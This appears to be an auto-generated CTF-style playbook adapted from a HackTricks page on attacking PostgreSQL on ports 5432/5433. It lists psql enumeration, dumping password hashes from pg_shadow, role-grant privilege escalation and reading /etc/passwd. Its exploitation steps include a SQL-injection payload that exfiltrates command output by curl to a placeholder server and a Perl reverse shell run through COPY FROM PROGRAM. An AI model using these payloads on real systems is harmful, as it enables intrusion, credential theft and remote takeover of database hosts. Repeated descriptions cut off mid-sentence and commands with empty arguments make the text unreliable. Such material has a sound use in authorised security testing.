# 5432,5433 - Pentesting Postgresql

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3880197904913A60`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-postgresql.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-postgresql.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

PostgreSQL is described as an object-relational database system that is open source. This system not only utilizes the SQL language but also enhances it with additional features. Its capabilities allow it to handle a wide range of data types and operations, making it a versatile choice for developers and organizations. Default port: 5432, and if this port is already in use it seems that postgresql will use the next port (5433 probably) which is not in use.

## Concept

PostgreSQL is described as an object-relational database system that is open source. This system not only utilizes the SQL language but also enhances it with additional features. Its capabilities allow it to handle a wide range of data types and operations, making it a versatile choice for developers and organizations. Default port: 5432, and if this port is already in use it seems that postgresql will use the next port (5433 probably) which is not in use.

## Objective

Reproduce the documented solution for 5432,5433 - Pentesting Postgresql and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Connect & Basic Enum
- Connect & Basic Enum (command 2)
- Port scanning

## Tools

curl, python, file

## Phases

### analysis: **Basic Information**

PostgreSQL is described as an object-relational database system that is open source. This system not only utilizes the SQL language but also enhances it with additional features. Its capabilities allow it to handle a wide range of data types and operations, making it a versatile choice for developers and organizations. Default port: 5432, and if this port is already in use it seems that postgresql will use the next port (5433 probably) which is not in use.

**Expected:** PORT     STATE SERVICE
5432/tcp open  pgsql

### enumeration: Connect & Basic Enum

{% hint style="warning" %} If running \list you find a database called rdsadmin you know you are inside an AWS postgresql database. {% endhint %} For more information about how to abuse a PostgreSQL database check: {% content-ref url="../pentesting-web/sql-injection/postgresql-injection/" %} postgresql-injection {% endcontent-ref %}

```bash
psql -U  # Open psql console with user
psql -h  -U  -d  # Remote connection
psql -h  -p  -U  -W   # Remote connection
```

### enumeration: Connect & Basic Enum (command 2)

{% hint style="warning" %} If running \list you find a database called rdsadmin you know you are inside an AWS postgresql database. {% endhint %} For more information about how to abuse a PostgreSQL database check: {% content-ref url="../pentesting-web/sql-injection/postgresql-injection/" %} postgresql-injection {% endcontent-ref %}

Documented artifact:
psql -h localhost -d  -U  #Password will be prompted
\list # List databases
\c  # use the database
\d # List tables
\du+ # Get users roles

# Get current user
SELECT user;

# Get current database
SELECT current_catalog;

# List schemas
SELECT schema_name,schema_owner FROM information_schema.schemata;
\dn+

#List databases
SELECT datname FROM pg_database;

#Read credentials (usernames + pwd hash)
SELECT usename, passwd from pg_shadow;

# Get languages
SELECT lanname,lanacl FROM pg_language;

# Show installed extensions
SHOW rds.extensions;
SELECT * FROM pg_extension;

# Get history of commands executed
\s

### recon: **Port scanning**

According to this research, when a connection attempt fails, dblink throws an sqlclient_unable_to_establish_sqlconnection exception including an explanation of the error. Examples of these details are listed below. Host is down DETAIL: could not connect to server: No route to host Is the server running on host "{target_ip}" and accepting TCP/IP connections on port 5678? Port is closed Port is open or Port is open or filtered In PL/pgSQL functions, it is currently not possible to obtain exception det

Documented artifact:
SELECT * FROM dblink_connect('host={target_ip}
                              port=5678
                              user=name
                              password=<REDACTED_SECRET>
                              dbname=abc
                              connect_timeout=10');

**Expected:** DETAIL:  could not connect to server: Connection refused Is  the  server
running on host "{target_ip}" and accepting TCP/IP connections on port 5678?
...
DETAIL:  server closed the connection unexpectedly This  probably  means
the server terminated abnormally before or while processing the request
...
DETAIL:  FATAL:  password authentication failed for user "name"
...
DETAIL:  could not connect to server: Connection timed out Is the server
running on host "{target_ip}" and accepting TCP/IP connections on port 5678?

**Fallback:** when a connection attempt fails, dblink throws an sqlclient_unable_to_establish_sqlconnection exception including an explanation of the error.

### analysis: Interesting Groups

If you are a member of pg_execute_server_program you can execute programs If you are a member of pg_read_server_files you can read files If you are a member of pg_write_server_files you can write files {% hint style="info" %} Note that in Postgres a user, a group and a role is the same. It just depend on how you use it and if you allow it to login. {% endhint %}

Documented artifact:
# Get users roles
\du

#Get users roles & groups
# r.rolpassword
# r.rolconfig,
SELECT 
      r.rolname, 
      r.rolsuper, 
      r.rolinherit,
      r.rolcreaterole,
      r.rolcreatedb,
      r.rolcanlogin,
      r.rolbypassrls,
      r.rolconnlimit,
      r.rolvaliduntil,
      r.oid,
  ARRAY(SELECT b.rolname
        FROM pg_catalog.pg_auth_members m
        JOIN pg_catalog.pg_roles b ON (m.roleid = b.oid)
        WHERE m.member = r.oid) as memberof
, r.rolreplication
FROM pg_catalog.pg_roles r
ORDER BY 1;

# Check if current user is superiser
## If response is "on" then true, if "off" then false
SELECT current_setting('is_superuser');

# Try to grant access to groups
## For doing this you need to be admin on the role, superadmin or have CREATEROLE role (see next section)
GRANT pg_execute_server_program TO "username";
GRANT pg_read_server_files TO "username";
GRANT pg_write_server_files TO "username";
## You will probably get this error: 
## Cannot GRANT on the "pg_write_server_files" role without being a member of the role.

# Create new role (user) as member of a role (group)
CREATE ROLE u

### analysis: Read directories and files

From this commit members of the defined DEFAULT_ROLE_READ_SERVER_FILES group (called pg_read_server_files) and super users can use the COPY method on any path (check out convert_and_check_filename in genfile.c): {% hint style="warning" %} Remember that if you aren't super user but has the CREATEROLE permissions you can make yourself member of that group: More info. {% endhint %} There are other postgres functions that can be used to read file or list a directory. Only superusers and users with e

Documented artifact:
# Read file
CREATE TABLE demo(t text);
COPY demo from '/etc/passwd';
SELECT * FROM demo;

### analysis: Read directories and files (command 2)

From this commit members of the defined DEFAULT_ROLE_READ_SERVER_FILES group (called pg_read_server_files) and super users can use the COPY method on any path (check out convert_and_check_filename in genfile.c): {% hint style="warning" %} Remember that if you aren't super user but has the CREATEROLE permissions you can make yourself member of that group: More info. {% endhint %} There are other postgres functions that can be used to read file or list a directory. Only superusers and users with e

Documented artifact:
GRANT pg_read_server_files TO username;

### analysis: Read directories and files (command 3)

From this commit members of the defined DEFAULT_ROLE_READ_SERVER_FILES group (called pg_read_server_files) and super users can use the COPY method on any path (check out convert_and_check_filename in genfile.c): {% hint style="warning" %} Remember that if you aren't super user but has the CREATEROLE permissions you can make yourself member of that group: More info. {% endhint %} There are other postgres functions that can be used to read file or list a directory. Only superusers and users with e

Documented artifact:
# Before executing these function go to the postgres DB (not in the template1)
\c postgres
## If you don't do this, you might get "permission denied" error even if you have permission

select * from pg_ls_dir('/tmp');
select * from pg_read_file('/etc/passwd', 0, 1000000);
select * from pg_read_binary_file('/etc/passwd');

# Check who has permissions
\df+ pg_ls_dir
\df+ pg_read_file
\df+ pg_read_binary_file

# Try to grant permissions
GRANT EXECUTE ON function pg_catalog.pg_ls_dir(text) TO username;
# By default you can only access files in the datadirectory
SHOW data_directory;
# But if you are a member of the group pg_read_server_files
# You can access any file, anywhere
GRANT pg_read_server_files TO username;
# Check CREATEROLE privilege escalation

### analysis: Simple File Writing

Only super users and members of pg_write_server_files can use copy to write files. {% code overflow="wrap" %} {% hint style="warning" %} Remember that if you aren't super user but has the CREATEROLE permissions you can make yourself member of that group: More info. {% endhint %} Remember that COPY cannot handle newline chars, therefore even if you are using a base64 payload you need to send a one-liner.\ A very important limitation of this technique is that copy cannot be used to write binary fi

Documented artifact:
copy (select convert_from(decode('','base64'),'utf-8')) to '/just/a/path.exec';

### analysis: Simple File Writing (command 2)

Only super users and members of pg_write_server_files can use copy to write files. {% code overflow="wrap" %} {% hint style="warning" %} Remember that if you aren't super user but has the CREATEROLE permissions you can make yourself member of that group: More info. {% endhint %} Remember that COPY cannot handle newline chars, therefore even if you are using a base64 payload you need to send a one-liner.\ A very important limitation of this technique is that copy cannot be used to write binary fi

Documented artifact:
GRANT pg_write_server_files TO username;

### exploitation: **RCE to program**

Since version 9.3, only super users and member of the group pg_execute_server_program can use copy for RCE (example with exfiltration: Example to exec: {% hint style="warning" %} Remember that if you aren't super user but has the CREATEROLE permissions you can make yourself member of that group: More info. {% endhint %} Or use the multi/postgres/postgres_copy_from_program_cmd_exec module from metasploit.\ More information about this vulnerability here. While reported as CVE-2019-9193, Postges de

Documented artifact:
'; copy (SELECT '') to program 'curl http://YOUR-SERVER?f=`ls -l|base64`'-- -

### exploitation: **RCE to program** (command 2)

Since version 9.3, only super users and member of the group pg_execute_server_program can use copy for RCE (example with exfiltration: Example to exec: {% hint style="warning" %} Remember that if you aren't super user but has the CREATEROLE permissions you can make yourself member of that group: More info. {% endhint %} Or use the multi/postgres/postgres_copy_from_program_cmd_exec module from metasploit.\ More information about this vulnerability here. While reported as CVE-2019-9193, Postges de

```bash
#PoC
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
DROP TABLE IF EXISTS cmd_exec;

#Reverse shell
#Notice that in order to scape a single quote you need to put 2 single quotes
COPY files FROM PROGRAM 'perl -MIO -e ''$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"{target_ip}:80");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;''';
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-postgresql.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-postgresql.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
